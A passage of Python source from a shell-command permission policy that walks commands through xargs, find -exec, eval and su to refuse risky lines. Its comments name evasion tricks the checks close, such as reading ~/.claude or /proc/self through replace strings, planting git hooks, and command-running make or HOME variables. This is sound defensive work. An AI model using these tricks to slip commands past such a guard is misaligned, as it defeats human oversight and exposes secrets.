        """Walk one command. ``marker`` is the text ``find -exec`` (``{}``) or ``xargs -I``
        puts its input in place of, inherited by what the command runs (1.2.1): a shell
        line holding it is decided by that input, so it is refused. ``at`` is where the
        command sits: a :class:`_Segment`'s own, else the command that runs it."""
        if depth > _MAX_DEPTH:
            raise _Unanalyzable("its wrappers nest too deep")
        plain = loose = False
        if isinstance(argv, _Segment):
            at, plain, scope, loose = argv.at, argv.plain, argv.scope, argv.loose
        if plain and at is not None:
            for name in _sure_names(argv):
                earliest = self.sure.setdefault(name, {})
                if scope not in earliest or at < earliest[scope]:
                    earliest[scope] = at
        if loose and at is not None:
            for name in _sure_names(argv):
                self.assign_places.setdefault((name, scope), []).append(at)
        launched: list[Inner] = []  # what PAGER= and the like name, then what options run
        own_lines: list[Inner] = []  # (1.2.1) what the program itself runs, of `launched`
        self.assigned.update(_assigned_names(argv))
        self.assignments += _assignments(argv)
        if isinstance(argv, _Segment) and argv.body_line:
            self.body_line = True
        for name, value in _assignments(argv) + _loop_values(argv):
            given = self.values.setdefault(name, [])
            if value not in given:
                given.append(value)
                self.make_risky = self.make_risky or _make_value_runs(value)
            if at is not None:
                self.value_places.setdefault(name, []).append((at, value))
        # (1.2.1) in text only 1.2.1 walks, an unread variable is unsure, never an array:
        # an array hides a `${F:-WORD}` default that main read
        unread = _unread_variables(argv)
        if beside_walk:
            self.reset |= unread
        else:
            self.arrays |= unread
        resets = _reset_variables(argv) | _expansion_assignments(argv)
        if _EVERY_VARIABLE in resets:
            self.reset_all = True
            if loose and at is not None:
                self.reset_all_places.setdefault(scope, []).append(at)
        self.reset |= resets
        if loose and at is not None:
            for name in unread | resets:
                self.reset_places.setdefault((name, scope), []).append(at)
        for name in _unset_names(argv):
            given = self.values.setdefault(name, [])
            if "" not in given:
                given.append("")
        argv = _command_words(argv, launched, lenient=self.lenient_vars)
        if self.decode:
            argv = _without_prefixes(argv, launched)
        if self.decode in (_ALIAS_READING, _ALIAS_ZSH):
            # a system directory's program spelled another way, read as that file (1.2.1)
            argv = [_lexical_program(word) or word for word in argv]
        inner: list[Inner] = []
        feeds, appends = fed, extended
        program = ""
        new_reader = False
        if argv:
            raw = argv
            self.raw.append(raw)
            self.raw_at.append(at)
            self.feeds.append(fed)
            argv, found = _normalized(argv)
            launched += found.launched
            own_lines = found.launched
            program = _program(argv[0])
            # only lines an option names: a PAGER= value is no word of this command. The
            # lines 1.2.1 walks beside a command (eval, trap, alias, the other shells) are
            # not listed, so the command's own words are still read as before as well.
            other_shell = program not in _SHELLS and _is_shell(program)
            # (1.3.1) the readers added in 1.3.1 leave their command's words read as before,
            # so a glob after `sort --compress-program` is still read as the files it names
            walked_beside = (
                program in _WALKED_BESIDE
                or other_shell
                or program in _READ_AS_BEFORE
                or _tool_name(argv[0]) in _READ_AS_BEFORE
            )
            if not (program in _WALKED_BESIDE or other_shell):
                # (1.3.1) a command an option or a PAGER= starts reads what the program
                # feeds it: `sort --compress-program=sqlite3`, `PAGER=sqlite3 git log`
                for item in launched:
                    _refuse_stdin_tool(item, program)
            tool = _tool_name(argv[0])
            if (
                fed
                and tool in ("sqlite3", "psql", "mysql", "mariadb")
                and (
                    (marker is not None and _marker_in_commands(argv, marker, tool))
                    or (marker is None and extended and tool == "sqlite3")
                )
            ):
                # (1.3.1) `xargs -I{} sqlite3 :memory: {}`: the input is the SQL it runs
                raise _Unanalyzable(f"xargs or find gives {tool} the commands it runs")
            if _tool_name(argv[0]) in ("make", "gmake") and self.make_risky:
                # (1.3.1) make reads the environment as variables: `export CFLAGS='$(...)'`
                raise _Unanalyzable("it runs make with a variable that runs a command")
            if _tool_name(argv[0]) in _RC_FILE_TOOLS and _HOME_VARIABLES & self.values.keys():
                # (1.3.1) `HOME=/tmp/e psql`: psql runs $HOME/.psqlrc, as PSQLRC= does
                raise _Unanalyzable(f"it points {program} at startup files the policy cannot see")
            if _tool_name(argv[0]) in _SHELL_PREFIX_PROGRAMS and "SHELL" in self.values:
                raise _SetsVariable("it sets SHELL")  # (1.3.1) `export SHELL=x; split ...`
            self.lines.append(
                frozenset()
                if walked_beside
                else frozenset(i for i in found.launched if isinstance(i, str))
            )
            if program in (".", "source") or (
                program in ("eval", "trap") and any(word in self.dollar for word in argv[1:])
            ):
                # (1.2.1) text that may set any variable: a sourced file, or eval of a
                # value the shell expands (`eval "$G"`; eval's own quoted text is walked)
                self.reset_all = True
                if loose and at is not None:
                    self.reset_all_places.setdefault(scope, []).append(at)
            new_reader = program in _NEW_READERS or other_shell
            self.writes += [_Write(option, target, program) for option, target in found.writes]
            # (1.3.2) where a writer writes in its own arguments: `cp x .git/hooks/pre-commit`,
            # and through each program a `$` word may be (`X=cp; cd .git/hooks && $X a b`)
            braced = _braced_argvs(argv, self.globbed)
            commands = [
                argv,
                *_program_values(argv, self.values, self.arrays),
                *_operand_values(argv, self.values, self.arrays, self.dollar),
                *(braced or ()),
            ]
            if any(
                _writer_name(part[0]) in _WRITERS
                for command in commands
                for part in _coreutils_argvs(command)
                if part
            ):
                if braced is None:  # more brace forms than the walk reads
                    self.writes.append(_Write(program, _INPUT_TARGET, program, at, writer=True))
                changed = self.changed_names()  # worked out for writers only: it is O(line)
                self.writes += [
                    _Write(
                        found.option,
                        found.target,
                        program,
                        at,
                        writer=True,
                        joined=found.joined,
                        dots=found.dots,
                        base=found.base,
                        directory=found.directory,
                    )
                    for command in commands
                    for found in _writer_writes(
                        command,
                        extended,
                        self.assigned,
                        marker,
                        self.find_named,
                        self.dollar,
                        changed,
                    )
                ]
            if _array_program(argv, self.arrays):
                # (1.3.2) `X=(cp a); "${X[@]}" b`: a program the line's array gives, unread
                self.writes.append(_Write(program, _INPUT_TARGET, program, at, writer=True))
            self.everything.append(argv)
            self.everything_at.append(at)
            self.extended.append(extended)
            wrapper = _wrapper(program)
            inner = wrapper(argv) if wrapper is not None else []
            first = inner[0] if inner and isinstance(inner[0], list) else None
            # Counted on the words as written: git's global options are not in `argv` now.
            sliced = first is not None and len(first) < len(raw) and raw[-len(first) :] == first
            self.own.append(len(raw) - len(first) if sliced and first is not None else len(raw))
            if (marker and marker in argv[0]) or (fed and wrapper is not None and not inner):
                self.input_program = True
            if not inner:
                _refuse_shell_text(argv)
                if marker and _hands_words_to_a_shell(argv) and _marker_in_text(argv, marker):
                    raise _Unanalyzable(
                        "the text a shell runs holds the input find or xargs puts in it"
                    )
                if program in (".", "source") and (
                    _reads_a_descriptor(argv)
                    or any(
                        _reads_a_descriptor([program, value])
                        for word in argv[1:3]
                        if "$" in word
                        for value in (_with_values(word, self.values, self.arrays) or [])
                    )
                ):
                    raise _Unanalyzable("it runs commands it reads from stdin")
                self.leaves.append(argv)
                self.fed.append(fed)
                if wrapper is _shell or (
                    _is_shell(program) and not any(isinstance(i, str) for i in found.launched)
                ):
                    self.scripts.append((argv, _script_operand(argv)))
            feeds = fed or wrapper in (_xargs, _find) or program in ("gfind", "gxargs")
            if wrapper is _find or program == "gfind":
                marker = "{}"
            elif wrapper is _xargs or program == "gxargs":
                marker = _xargs_replace(argv)[0] or marker
            # A shell's -c line gets them as $0, $1 ... (a `$` the line shows), not as words.
            appends = (extended or wrapper is _xargs) and wrapper is not _shell
        # What a wrapper runs gets the words xargs adds; what an option names does not.
        # eval runs its line here, in this shell (1.2.1): placed at eval's own place, its
        # values reaching the line around it; trap's and alias's text runs later, so its
        # values reach only that text.
        within: tuple[tuple[int, ...], bool, tuple[int, ...]] | None = None
        if at is not None and program == "eval":
            within = (at, plain, scope)
        elif at is not None and program in ("trap", "alias"):
            within = (at, True, at)
        own_ids = {id(line) for line in own_lines}  # (1.3.1) a set: `any(...)` was quadratic
        # (1.3.2) find's -name pattern names what {} is; -execdir runs elsewhere
        kind = _wrapper(program) if program else None
        finding = kind is _find or program == "gfind"
        named = self.find_named
        names_for = _find_names(argv) if finding else {}
        if finding or kind is _xargs or program == "gxargs":
            self.find_named = None  # an xargs marker is stdin's now
        elsewhere = _find_elsewhere(argv) if finding else []
        for items, appended in ((inner, appends), (launched, False)):
            for item in items:
                if isinstance(item, str) and marker and marker in item:
                    raise _Unanalyzable(
                        "the line its shell runs holds the input find or xargs puts in it"
                    )
                if finding:  # (1.3.2) the names this action's own chain gives {}
                    from_find = isinstance(item, list) and items is inner
                    self.find_named = names_for.get(tuple(item)) if from_find else None
                own = id(item) in own_ids
                placed = within if own else None
                beside = beside_walk or (new_reader and own)
                pieces = _segments(item, self, placed, beside) if isinstance(item, str) else [item]
                start = len(self.writes)
                for segment in pieces:
                    self.command(segment, depth + 1, feeds, appended, marker, at, scope, beside)
                if item in elsewhere:
                    self.writes[start:] = [
                        replace(write, elsewhere=True) for write in self.writes[start:]
                    ]
        self.find_named = named


#: A program name a refusal may show; anything else (a path such as ``.env`` run as the
#: program) is shown as "the command", so the refusal never quotes a denied path.
_PLAIN_PROGRAM = re.compile(r"[A-Za-z][A-Za-z0-9_+-]*(?:\.[A-Za-z0-9]+)?", re.ASCII)


def _label(program: str) -> str:
    return f"`{program}`" if _PLAIN_PROGRAM.fullmatch(program) else "the command"


def _unknown_value(
    word: str, walk: _Walk, at: tuple[int, ...] | None = None, depth: int = 0
) -> bool:
    """Whether ``word`` holds a ``$NAME`` / ``${NAME...}`` whose value the line does not
    surely give at ``at``, where the word's command sits (``$HOME`` and ``$PWD`` are read
    as a home and the working directory). Since 1.2.1 a value counts only where the line
    surely set it first (:meth:`_Walk.sure_of`)."""
    if "$" not in word:
        return False
    for match in _EXPANSION.finditer(word):
        braced, bare = match.group(1), match.group(2)
        parsed = _BRACED.fullmatch(braced) if braced is not None else None
        name = bare if bare is not None else (parsed.group(2) if parsed else "")
        if parsed is not None:  # (1.2.1) `${F:+$V}`: the word an operator gives is read too
            operator = _DEFAULTING.match(parsed.group(3))
            word_part = parsed.group(3)[operator.end() :] if operator else ""
            if "$" in word_part and (
                depth >= _MAX_VALUE_DEPTH or _unknown_value(word_part, walk, at, depth + 1)
            ):
                return True
        if name in ("HOME", "PWD"):
            continue
        if not name or name not in walk.values or not walk.sure_of(name, at):
            return True
        # (1.2.1) a value that is itself a `$` the shell decides (`F=$G`, `for F in "$@"`,
        # `F=$1h`): read with no place, so only $HOME and $PWD count as known in it
        if any(
            "$" in value
            and (depth >= _MAX_VALUE_DEPTH or _unknown_value(value, walk, None, depth + 1))
            for value in walk.values[name]
        ):
            return True
    return "$" in _EXPANSION.sub("", word.replace("$'", "").replace('$"', ""))


def _replace_strings_embedded(argv: list[str]) -> bool:
    """Whether ``xargs -I R`` / ``-i`` / ``--replace``, or ``find -exec`` / ``-execdir`` /
    ``-ok`` / ``-okdir``, puts its input inside a longer word (``cat /proc/self/{}``,
    ``cat ~/.claude/%``): that path is not known until it runs."""
    program = _program(argv[0])
    if program == "xargs":
        replace, start = _xargs_replace(argv)
        return replace is not None and any(
            replace in word and word != replace for word in argv[start:]
        )
    if program in ("find", "gfind"):
        executing = False
        for word in argv[1:]:
            if word in ("-exec", "-execdir", "-ok", "-okdir"):
                executing = True
            elif word in (";", "+"):
                executing = False
            elif executing and "{}" in word and word != "{}":
                return True
    return False


#: xargs's short options that take a value, attached or as the next word, and those whose
#: value may only be attached (GNU findutils 4.10).
_XARGS_SHORT_VALUES = frozenset("adELnPsI")
_XARGS_SHORT_OPTIONAL = frozenset("eil")
_XARGS_LONG_VALUES = frozenset(
    {"--arg-file", "--delimiter", "--max-args", "--max-procs", "--max-chars"}
    | {"--process-slot-var"}  # --eof[=S] and --max-lines[=N] take theirs attached only
)


def _xargs_replace(argv: list[str]) -> tuple[str | None, int]:
    """The replace string an ``xargs`` takes (``-I R``, ``-IR``, ``-i``/``-iR``,
    ``--replace[=R]``), or None, and the index its command starts at, read with xargs's
    own option table: each option's value is skipped and a cluster is read letter by letter
    (1.2.1: until then any other option was read as taking no value, so ``-P 1 -I {}`` and
    ``-0I{}`` hid the replace string). An option it does not know ends the reading; the
    wrapper itself refuses one."""
    replace: str | None = None
    index = 1
    while index < len(argv):
        word = argv[index]
        if word == "--":
            return replace, index + 1
        if not word.startswith("-") or word == "-":
            break
        index += 1
        if word.startswith("--"):
            name, eq, value = word.partition("=")
            if name == "--replace":
                replace = value or "{}"
            elif name in _XARGS_LONG_VALUES and not eq:
                index += 1
            continue
        for position, letter in enumerate(word[1:], start=1):
            attached = word[position + 1 :]
            if letter in _XARGS_SHORT_VALUES:
                value = attached
                if not attached:
                    value = argv[index] if index < len(argv) else ""
                    index += 1
                if letter == "I":
                    replace = value or "{}"
                break
            if letter in _XARGS_SHORT_OPTIONAL:
                if letter == "i":
                    replace = attached or "{}"
                break
    return replace, index


def _reader_fed(argv: list[str], fed: bool) -> bool:
    """Whether a file reader runs on paths ``xargs`` hands it (``xargs cat``), or ``parallel``
    reads from stdin for it (``parallel cat``)."""
    program = _program(argv[0])
    if program == "parallel":
        return (
            ":::" not in argv
            and "::::" not in argv
            and any(_program(word) in _FILE_READERS for word in argv[1:])
        )
    return fed and program in _FILE_READERS


def _handed_paths_unknown(walk: _Walk) -> bool:
    """Whether ``xargs`` or ``parallel`` in the line hands on input it does not spell out:
    anything but ``echo`` / ``printf`` of literal words feeds it (``ls | xargs cat``, ``xargs
    cat < list``). Only then is a file reader they run held."""
    if not any(_program(argv[0]) in ("xargs", "parallel") for argv in walk.raw):
        return False
    if walk.reads or walk.herestrings:
        return True
    feeders = [
        argv
        for argv, fed in zip(walk.raw, walk.feeds, strict=True)
        if not fed and _program(argv[0]) not in ("xargs", "parallel")
    ]
    return not feeders or any(
        _program(argv[0]) not in ("echo", "printf")
        or any(word in walk.dollar or word in walk.globbed for word in argv[1:])
        for argv in feeders
    )


def _dot_globbing(walk: _Walk) -> bool:
    """Whether the line may change how its globs expand: a ``GLOBIGNORE`` it sets (bash then
    matches dot files) or (1.3.2) a ``BASHOPTS`` it sets or may set (a bash it starts reads
    its options from it), or a word naming ``dotglob``, ``globstar``, ``extglob`` or zsh's
    ``GLOB_DOTS`` (``shopt -s dotglob``, ``setopt globdots``; any case, underscores
    dropped). Every glob in such a line is held unless it is denied outright."""
    if {"GLOBIGNORE", "BASHOPTS"} & (walk.assigned | walk.reset):
        return True
    if any(_zsh_glob_dots(argv) for argv in walk.raw):
        return True
    return any(
        any(option in folded for option in ("dotglob", "globdots", "globstar", "extglob"))
        for argv in walk.raw
        for folded in (word.lower().replace("_", "") for word in argv)
    )


def _dot_names(name: str) -> list[str]:
    """The dot-file names a glob ``name`` that starts with a wildcard matches, as globs that
    start with the dot (1.3.2): each leading wildcard that can match the dot does, those
    before it matching nothing (``*`` alone may), so ``*.py`` is ``.*.py``, ``..py`` and
    ``.py``, ``*?git`` and ``*[.]git`` give ``.git``, and a bracket that holds the dot, a
    range or class with it, or a negation, takes it. Each is no wildcard-led name, so
    :meth:`ShellCommandPolicy._glob_written` reads it whole."""
    found: list[str] = []
    index = 0
    while index < len(name):
        char = name[index]
        if char == "*":
            found += ["." + name[index:], "." + name[index + 1 :]]
            index += 1
            continue
        if char == ".":
            found.append(name[index:])
        elif char == "?":
            found.append("." + name[index + 1 :])
        elif char == "[":
            close = _bracket_end(name, index)
            if close != -1 and _bracket_takes_dot(name[index + 1 : close]):
                found.append("." + name[close + 1 :])
        break
    return [dotted for dotted in dict.fromkeys(found) if dotted not in (".", "..")]


def _bracket_end(name: str, start: int) -> int:
    """Where the bracket expression opened at ``start`` closes, or -1."""
    index = start + 1
    if name[index : index + 1] in ("!", "^"):
        index += 1
    if name[index : index + 1] == "]":
        index += 1
    while index < len(name):
        if name.startswith("[:", index):
            close = name.find(":]", index + 2)
            index = close + 2 if close != -1 else index + 1
        elif name[index] == "]":
            return index
        else:
            index += 1
    return -1


def _bracket_takes_dot(content: str) -> bool:
    """Whether a bracket expression's ``content`` may match ``.``: a negation (read as
    taking it), the dot, a class that holds it, or a range across it."""
    if content[:1] in ("!", "^") or "." in content:
        return True
    if any(f"[:{name}:]" in content for name in ("punct", "graph", "print")):
        return True
    return any(
        content[i + 1] == "-" and content[i] <= "." <= content[i + 2]
        for i in range(len(content) - 2)
    )


def _zsh_glob_dots(argv: list[str]) -> bool:
    """Whether ``argv`` may set zsh's ``GLOB_DOTS`` by its letter (1.3.2): ``-4`` (or ``+4``)
    in an option word of zsh, ``set`` or ``setopt`` (``zsh -4 -c ...``, ``set -4``)."""
    if not argv:
        return False
    name = _writer_name(argv[0])
    if not (name.startswith("zsh") or name in ("set", "setopt", "unsetopt")):
        return False
    return any(word[:1] in ("-", "+") and word[:2] != "--" and "4" in word for word in argv[1:])


def _climbed(text: str) -> str | None:
    """For a relative path that climbs above the line's directory (``../../proc/x``), what
    follows the climb (``proc/x``; ``""`` for ``..`` alone); None for any other path."""
    if text.startswith(("/", "~")):
        return None
    parts = _normalized_target(text).split("/")
    if parts[0] != "..":
        return None
    return "/".join(part for part in parts if part != "..")


def _climbs_twice(text: str) -> bool:
    """Whether a relative path climbs two or more directories (``../../NAME``)."""
    return _normalized_target(text).startswith("../..")


def _known_text(word: str, walk: _Walk) -> str:
    """The text bash gives ``word`` when the line spells it only as a ``$'...'`` /
    ``$"..."`` string with one meaning; the word as written when a plain ``$`` word shares
    the spelling (``cat "$F" $"F"``, which until 1.2.0 read the variable as the text ``F``)
    or the spelling has several meanings."""
    texts = walk.meanings.get(word, [])
    if word in walk.plain or len(texts) != 1:
        return word
    return texts[0]


def _further_readings(walk: _Walk) -> list[int]:
    """The further readings :meth:`ShellCommandPolicy.decide` takes (1.2.0), as
    :attr:`_Walk.decode` modes: bash's when a word holds a ``$'...'`` / ``$"..."`` string or
    a command follows a keyword or precommand word, and zsh's when it reads such a word
    differently."""
    modes: list[int] = []
    if walk.meanings:
        modes = [1, 2] if walk.zsh_differs else [1]
    elif any(argv and argv[0] in _COMMAND_PREFIXES for argv in walk.everything):
        modes = [1]
    # a program spelled through `//`, `/./` or `..` (`/usr/bin/../bin/rm`), 1.2.1: a reading
    # of its own, so readings 1 and 2 stay as they were and only refusals are added
    if _has_alias(walk):
        modes.append(_ALIAS_READING)
    return modes


def _schedule_alias(modes: list[int], mode: int, walk: _Walk) -> None:
    """Add the alias reading for a decoded reading that shows a path alias: zsh's for
    reading 2, bash's for the rest (1.2.1)."""
    target = _ALIAS_ZSH if mode == 2 else _ALIAS_READING
    if mode not in (_ALIAS_READING, _ALIAS_ZSH) and target not in modes and _has_alias(walk):
        modes.append(target)


def _has_alias(walk: _Walk) -> bool:
    """Whether a word of ``walk`` spells a system directory's program another way (1.2.1)."""
    return any(_lexical_program(word) for argv in walk.raw for word in argv)


def _innermost_argvs(
    command: str | list[str], *, strict: bool = False, lenient_vars: bool = False
) -> list[tuple[list[str], bool]]:
    """The innermost commands a shell line (or one argv) runs, as :class:`ShellCommandPolicy`
    reads it: split with its scanner and followed through the wrappers it follows (``env``,
    ``sudo``, ``timeout``, ``sh -c``, ``xargs``, ``python -m`` ...).

    Each comes with whether a wrapper adds words to it when it runs (``xargs``,
    ``find -exec``). For callers that judge what a command runs, not whether it may run
    (``OIDCPublishWindowGuard`` reads package installs from it, 0.10.37).

    Raises:
        _Unanalyzable: What the policy itself refuses as unanalyzable: a substitution, an
            unclosed quote, a shell reading its program from stdin, inline code
            (:class:`_InlineCode`), an option a wrapper's parser does not know; and with
            ``strict`` (1.2.1) a further reading that fails or runs past the budget, as in
            ``decide``.
    """
    walk = _Walk.of(command, lenient_vars=lenient_vars)
    if strict and walk.input_program:
        raise _Unanalyzable("it runs a program its input names")
    leaves = list(zip(walk.leaves, walk.fed, strict=True))
    # Since 1.2.0 also as bash reads `$'...'` words (`$'npm' install x`) and the commands su
    # and runuser run; best effort, so those readings never refuse what the first admits.
    # The install checks pass `strict` (1.2.1): there a reading that fails, or the budget
    # running out, left leaves unread, and the check saw the line fetch less than it runs.
    try:
        extra = _further_leaves(
            command, walk, 0, _budget(command), strict=strict, lenient_vars=lenient_vars
        )
    except _Unanalyzable:
        if strict:
            raise
        extra = []
    seen = {(tuple(leaf), fed) for leaf, fed in leaves}
    for leaf, fed in extra:
        if (tuple(leaf), fed) not in seen:
            seen.add((tuple(leaf), fed))
            leaves.append((leaf, fed))
    return leaves


def _further_leaves(
    command: Any,
    walk: _Walk,
    depth: int,
    budget: list[int],
    *,
    strict: bool = False,
    fed: bool = False,
    lenient_vars: bool = False,
) -> list[tuple[list[str], bool]]:
    """The leaves of the readings :meth:`ShellCommandPolicy.decide` adds (1.2.0); with
    ``strict`` (1.2.1) a reading that fails, or the budget, raises instead of being left
    out, and ``fed`` is what :meth:`ShellCommandPolicy._decide` passes on."""
    readings = [walk]
    found: list[tuple[list[str], bool]] = []
    modes = _further_readings(walk)
    for mode in modes:
        try:
            meant = _Walk.of(command, decode=mode, stdin_fed=fed, lenient_vars=lenient_vars)
        except _Unanalyzable:
            if strict:
                raise
            continue
        readings.append(meant)
        if meant.zsh_differs and 2 not in modes:
            modes.append(2)
        _schedule_alias(modes, mode, meant)
        found += zip(meant.leaves, meant.fed, strict=True)
    if depth >= _MAX_DEPTH and not strict:
        return found
    for inner in _su_commands(readings, skip_unreadable=not strict):
        _charge(budget, inner)
        if depth >= _MAX_DEPTH or min(budget) < 0:
            if strict:
                raise _Unanalyzable("it nests too many commands to check")
            break  # best effort: what was read so far stands
        inner_fed = any(reading.stdin_fed for reading in readings)
        try:
            inner_walk = _Walk.of(inner, stdin_fed=inner_fed, lenient_vars=lenient_vars)
        except _Unanalyzable:
            if strict:
                raise
            continue
        found += zip(inner_walk.leaves, inner_walk.fed, strict=True)
        found += _further_leaves(
            inner,
            inner_walk,
            depth + 1,
            budget,
            strict=strict,
            fed=inner_fed,
            lenient_vars=lenient_vars,
        )
    return found
